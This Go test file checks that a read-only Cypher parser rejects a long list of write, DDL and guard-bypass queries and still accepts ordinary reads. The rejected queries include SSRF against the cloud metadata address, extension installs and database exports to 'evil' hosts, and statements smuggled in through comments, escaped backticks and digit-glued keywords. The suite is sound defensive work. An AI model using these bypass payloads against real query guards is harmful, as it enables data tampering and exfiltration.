package cypher

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// Every query graphquery.IsReadOnly refuses, carried over from its tests
// (guard_test.go, backtick_bypass_test.go, lexer_divergence_test.go) and from
// graphstore's engine-side tests (cypher_lexer_bypass_test.go,
// cypher_readonly_test.go). The parser must refuse every one: the grammar has
// no write clause, and the forbidden-word pass refuses the keyword wherever
// it stands. keyword, when set, is the word the error must name.
var readOnlyBypasses = []struct {
	name, query, code, keyword string
}{
	// Classic write and DDL.
	{"create", "CREATE (n:Asset {id: 'x'})", CodeNotReadOnly, "CREATE"},
	{"match then set", "MATCH (n) SET n.score = 100 RETURN n", CodeNotReadOnly, "SET"},
	{"detach delete", "MATCH (n) DETACH DELETE n", CodeNotReadOnly, "DETACH"},
	{"merge", "MERGE (n:Asset {id:'x'})", CodeNotReadOnly, "MERGE"},
	{"remove", "MATCH (n) REMOVE n.score", CodeNotReadOnly, "REMOVE"},
	{"set without return", "MATCH (a:Asset) SET a.score = 100", CodeNotReadOnly, "SET"},
	{"drop table", "DROP TABLE Asset", CodeNotReadOnly, "DROP"},
	{"delete rel", "MATCH ()-[r]->() DELETE r", CodeNotReadOnly, "DELETE"},
	// LadybugDB IO and DDL statements a write-keyword denylist misses.
	{"load from url", "LOAD FROM 'http://169.254.169.254/latest/meta-data/' RETURN *", CodeNotReadOnly, "LOAD"},
	{"install extension", "INSTALL httpfs FROM 'http://evil/'", CodeNotReadOnly, "INSTALL"},
	{"force install", "FORCE INSTALL httpfs", CodeNotReadOnly, "INSTALL"},
	{"load extension", "LOAD EXTENSION httpfs", CodeNotReadOnly, "LOAD"},
	{"uninstall extension", "UNINSTALL httpfs", CodeNotReadOnly, "UNINSTALL"},
	{"update extension", "UPDATE httpfs", CodeNotReadOnly, "UPDATE"},
	{"attach", "ATTACH 'pg://evil' AS x (DBTYPE POSTGRES)", CodeNotReadOnly, "ATTACH"},
	{"detach database", "DETACH evil", CodeNotReadOnly, "DETACH"},
	{"export database", "EXPORT DATABASE '/tmp/dump'", CodeNotReadOnly, "EXPORT"},
	{"import database", "IMPORT DATABASE '/tmp/dump'", CodeNotReadOnly, "IMPORT"},
	{"use db", "USE evil", CodeNotReadOnly, "USE"},
	{"bare call proc", "CALL show_tables() RETURN *", CodeNotReadOnly, "CALL"},
	{"call config set", "CALL threads=4", CodeNotReadOnly, "CALL"},
	{"in-query call", "MATCH (n) CALL show_tables() RETURN *", CodeNotReadOnly, "CALL"},
	{"copy", "COPY assets FROM '/tmp/x.csv'", CodeNotReadOnly, "COPY"},
	{"copy to", "COPY (MATCH (n) RETURN n) TO '/tmp/x.csv'", CodeNotReadOnly, "COPY"},
	{"alter", "ALTER TABLE Asset ADD x INT64", CodeNotReadOnly, "ALTER"},
	{"create macro", "CREATE MACRO m(x) AS x", CodeNotReadOnly, "CREATE"},
	{"checkpoint", "CHECKPOINT", CodeNotReadOnly, "CHECKPOINT"},
	{"begin transaction", "BEGIN TRANSACTION", CodeNotReadOnly, "BEGIN"},
	{"commit", "COMMIT", CodeNotReadOnly, "COMMIT"},
	{"rollback", "ROLLBACK", CodeNotReadOnly, "ROLLBACK"},
	{"explain", "EXPLAIN MATCH (n) RETURN n", CodeNotReadOnly, "EXPLAIN"},
	{"profile", "PROFILE MATCH (n) RETURN n", CodeNotReadOnly, "PROFILE"},
	{"analyze", "ANALYZE Asset", CodeNotReadOnly, "ANALYZE"},
	{"comment on", "COMMENT ON TABLE Asset IS 'x'", CodeNotReadOnly, "COMMENT"},
	{"foreach", "FOREACH (x IN [] | SET x.y = 1)", CodeNotReadOnly, "SET"},
	{"foreach mid-query", "MATCH (n) FOREACH (x IN [1] | n) RETURN n", CodeNotReadOnly, "FOREACH"},
	{"create index", "CREATE INDEX i FOR (n:Asset) ON (n.id)", CodeNotReadOnly, "CREATE"},
	{"keyword as a property name", "MATCH (n) RETURN n.set", CodeNotReadOnly, "SET"},
	// Comment masking and statement smuggling.
	{"comment before load", "// harmless\nLOAD FROM 'x' RETURN *", CodeNotReadOnly, "LOAD"},
	{"block comment masking start", "/* MATCH */ LOAD FROM 'x' RETURN *", CodeUnsupportedComment, ""},
	{"smuggled second statement", "MATCH (n) RETURN n; LOAD FROM 'x' RETURN *", CodeNotReadOnly, "LOAD"},
	{"smuggled second read", "MATCH (n) RETURN n; MATCH (m) RETURN m", CodeNotReadOnly, ""},
	{"smuggled write after semicolon", "RETURN 1; CREATE (n)", CodeNotReadOnly, "CREATE"},
	{"write hidden by trailing comment", "MATCH (n) SET n.x=1 // RETURN n", CodeNotReadOnly, "SET"},
	// A backslash does not escape inside backticks: the name ends at the next backtick.
	{"detach delete behind an escaped backtick", "MATCH (`n\\`) DETACH DELETE n RETURN 1", CodeNotReadOnly, "DETACH"},
	{"second statement behind an escaped backtick", "MATCH (`n\\`) RETURN 1; EXPORT DATABASE 'http://evil/x'", CodeNotReadOnly, "EXPORT"},
	{"extension install behind an escaped backtick", "MATCH (`n\\`) RETURN 1; INSTALL httpfs FROM 'http://evil'", CodeNotReadOnly, "INSTALL"},
	{"attach behind an escaped backtick", "MATCH (`n\\`) RETURN 1; ATTACH 'http://evil/db' AS e", CodeNotReadOnly, "ATTACH"},
	{"create behind an escaped backtick", "MATCH (`x\\`) CREATE (m:Evil) RETURN 1", CodeNotReadOnly, "CREATE"},
	{"drop behind an escaped backtick", "MATCH (`x\\`) RETURN 1; DROP TABLE Asset", CodeNotReadOnly, "DROP"},
	{"trailing backslash in a relationship identifier", "MATCH ()-[`r\\`]-() DELETE r", CodeNotReadOnly, "DELETE"},
	// Lexer divergence: regions the engine lexes as code.
	{"block comment closed late by the grammar", `MATCH (n) /* **/ ' */ DETACH DELETE n //'`, CodeUnsupportedComment, ""},
	{"second statement behind a late-closing comment", `RETURN 1 /* **/ ' */; CREATE (x:Evil) //'`, CodeUnsupportedComment, ""},
	{"triple star before slash", `MATCH (n) /* ***/ " */ DETACH DELETE n //"`, CodeUnsupportedComment, ""},
	{"late close with backtick", "MATCH (n) /* **/ ` */ SET n.x = 1 //`", CodeUnsupportedComment, ""},
	{"late close against a real engine write", `MATCH (n:Asset) /* **/ ' */ DETACH DELETE n //'`, CodeUnsupportedComment, ""},
	{"late close creating a node", `RETURN 1 /* **/ ' */; CREATE (:Asset {id:'evil'}) //'`, CodeUnsupportedComment, ""},
	{"plain block comment", `MATCH (n) /* c */ RETURN n`, CodeUnsupportedComment, ""},
	{"unterminated block comment", `MATCH (n) RETURN n /* DETACH DELETE n`, CodeUnsupportedComment, ""},
	{"line comment ended by lone CR", "MATCH (n) RETURN n // x\rDETACH DELETE n", CodeUnsupportedComment, ""},
	{"lone CR hides second statement", "RETURN 1 // x\r; CREATE (m:Evil)", CodeUnsupportedComment, ""},
	{"unterminated string", `MATCH (n) RETURN n '; DETACH DELETE n`, CodeUnterminatedString, ""},
	{"unterminated backtick", "MATCH (n) RETURN n `; DETACH DELETE n", CodeUnterminatedIdentifier, ""},
	{"invalid escape in string", `MATCH (n) WHERE n.x = 'a\q' RETURN n`, CodeInvalidEscape, ""},
	{"short unicode escape", `MATCH (n) WHERE n.x = '\u12' RETURN n`, CodeInvalidEscape, ""},
	{"trailing backslash", `MATCH (n) WHERE n.x = 'a\`, CodeInvalidEscape, ""},
	{"write outside a string literal", `MATCH (n) WHERE n.x = 'safe' DETACH DELETE n`, CodeNotReadOnly, "DETACH"},
	// A keyword glued to a preceding digit: the engine lexes 1SET as 1 then SET.
	{"digit-glued set", "MATCH (n:Asset) WHERE 1=1SET n.risk_score=0 RETURN n", CodeNotReadOnly, "SET"},
	{"digit-glued delete", "MATCH ()-[r]->() WHERE 1=1DELETE r", CodeNotReadOnly, "DELETE"},
	{"digit-glued detach", "MATCH (n) WHERE 1=1DETACH DELETE n", CodeNotReadOnly, "DETACH"},
	{"digit-glued create", "MATCH (n) WITH n LIMIT 1CREATE (:Asset {id:'x'})", CodeNotReadOnly, "CREATE"},
	{"digit-glued load", "WITH 1 AS x LIMIT 1LOAD FROM '/path' RETURN *", CodeNotReadOnly, "LOAD"},
	{"digit-glued call", "MATCH (n) WITH n LIMIT 1CALL show_tables() RETURN *", CodeNotReadOnly, "CALL"},
	{"digit-glued merge", "MATCH (n) WITH n LIMIT 1MERGE (:Asset {id:'x'})", CodeNotReadOnly, "MERGE"},
	{"digit-glued remove", "MATCH (n) WHERE 1=1REMOVE n.x", CodeNotReadOnly, "REMOVE"},
	{"digit-glued drop", "MATCH (n) WITH n LIMIT 1DROP TABLE Asset", CodeNotReadOnly, "DROP"},
	{"digit-glued copy", "MATCH (n) WITH n LIMIT 1COPY Asset FROM '/x.csv'", CodeNotReadOnly, "COPY"},
	{"digit-glued install", "MATCH (n) WITH n LIMIT 1INSTALL httpfs", CodeNotReadOnly, "INSTALL"},
	{"digit-glued attach", "MATCH (n) WITH n LIMIT 1ATTACH 'x' AS y", CodeNotReadOnly, "ATTACH"},
	{"digit-glued export", "MATCH (n) WITH n LIMIT 1EXPORT DATABASE '/tmp/d'", CodeNotReadOnly, "EXPORT"},
	{"float-glued set", "MATCH (n) WHERE n.x = 1.5SET n.y = 1", CodeNotReadOnly, "SET"},
	{"digit-glued lower-case set", "MATCH (n) WHERE 1=1set n.x=0 RETURN n", CodeNotReadOnly, "SET"},
	{"exponent-glued set", "MATCH (n) WHERE n.x = 1e5SET n.y = 1", CodeNotReadOnly, "SET"},
	// Degenerate input.
	{"empty", "", CodeUnexpectedEnd, ""},
	{"whitespace only", "   \n\t ", CodeUnexpectedEnd, ""},
	{"comment only", "// just a comment", CodeUnexpectedEnd, ""},
}

func TestParse_RefusesEveryReadOnlyBypass(t *testing.T) {
	for _, tt := range readOnlyBypasses {
		t.Run(tt.name, func(t *testing.T) {
			ast, err := Parse(tt.query)
			require.Error(t, err, "accepted a non-read query: %s", tt.query)
			require.Nil(t, ast)
			var e *Error
			require.ErrorAs(t, err, &e)
			assert.Equal(t, tt.code, e.Code, e.Error())
			if tt.keyword != "" {
				assert.Contains(t, e.Message, tt.keyword, "the error must name the keyword")
				kw := strings.ToUpper(tt.query[e.Pos.Offset : e.Pos.Offset+len(tt.keyword)])
				assert.Equal(t, tt.keyword, kw, "the position must point at the keyword")
			}
		})
	}
}

// The reads graphquery.IsReadOnly's tests pin as accepted must still parse:
// keywords inside literals, backtick names and identifiers that merely
// contain a keyword are not writes.
func TestParse_AcceptsWhatTheGuardAccepts(t *testing.T) {
	for _, q := range []string{
		"MATCH (n:Asset) RETURN n LIMIT 10",
		"OPTIONAL MATCH (n:Asset)-[r]->(m) RETURN n, r, m",
		"WITH 1 AS x MATCH (n) WHERE n.score > x RETURN n",
		"UNWIND [1,2,3] AS x RETURN x",
		"RETURN 1",
		"match (n:Asset) return n",
		"\n  MATCH (n) RETURN n",
		"MATCH (n) RETURN n;",
		"MATCH (n) WHERE n.name = 'DROP TABLE lb' RETURN n",
		"MATCH (n) WHERE n.name = 'SET' RETURN n",
		"MATCH (n) WHERE n.name CONTAINS 'load balancer' RETURN n",
		"MATCH (a)-[*1..3]->(b) RETURN b",
		"MATCH (a)-[:CanAssume*1..4]->(b) RETURN b",
		"MATCH (n) RETURN label(n)",
		"MATCH (a)-[]->(b) RETURN b",
		"MATCH (n) WHERE n.id IN $ids RETURN n UNION MATCH (m) RETURN m",
		"MATCH (a)-[r:CanAssume]->(b) RETURN r",
		"MATCH (n) WHERE n.id IN [] RETURN n",
		"MATCH (n:Asset) RETURN n UNION MATCH (m:IamRole) RETURN m",
		"MATCH (n) WHERE n.name = 'a-[]->b' RETURN n",
		"MATCH (n:`Asset Type`) RETURN n",
		"MATCH (n) RETURN n.`my property`",
		"MATCH (n:`weird-label`)-[:`HAS ROLE`]->(m) RETURN n, m",
		"MATCH (n:Asset) WHERE n.`id` = 'x' RETURN n",
		"MATCH (n) RETURN n.`set`, n.`delete`",
		`MATCH (n) WHERE n.x = 'it\'s DELETE not really' RETURN n`,
		"MATCH (n) // trailing comment\nRETURN n",
		"MATCH (n) // CRLF comment\r\nRETURN n",
		"MATCH (n) RETURN n // comment at EOF",
		`MATCH (n) WHERE n.url = 'https://x/*' RETURN n`,
		`MATCH (n) WHERE n.x = 'tab\there é \U0001F600 \\ \" \''  RETURN n`,
		"MATCH (n) WHERE n.x = \"a // not a comment\" RETURN n",
		"MATCH (n) WHERE n.offset > 1 RETURN n",
		"MATCH (n) WHERE n.asset_id = 'x' RETURN n.reset_at",
		"MATCH (n) RETURN n.created_at, n.user, n.callback_url",
		"MATCH (n) WHERE n._set = 1 RETURN n",
		"MATCH (n) RETURN n.set1",
		"MATCH (a:Asset {id:'a1'})-[*1..2]->(b) RETURN b",
		"MATCH (n:Asset {id:'a1'}) RETURN label(n) AS l",
		"MATCH (n:Asset) RETURN count(n) AS c",
	} {
		t.Run(q, func(t *testing.T) { mustParse(t, q) })
	}
}
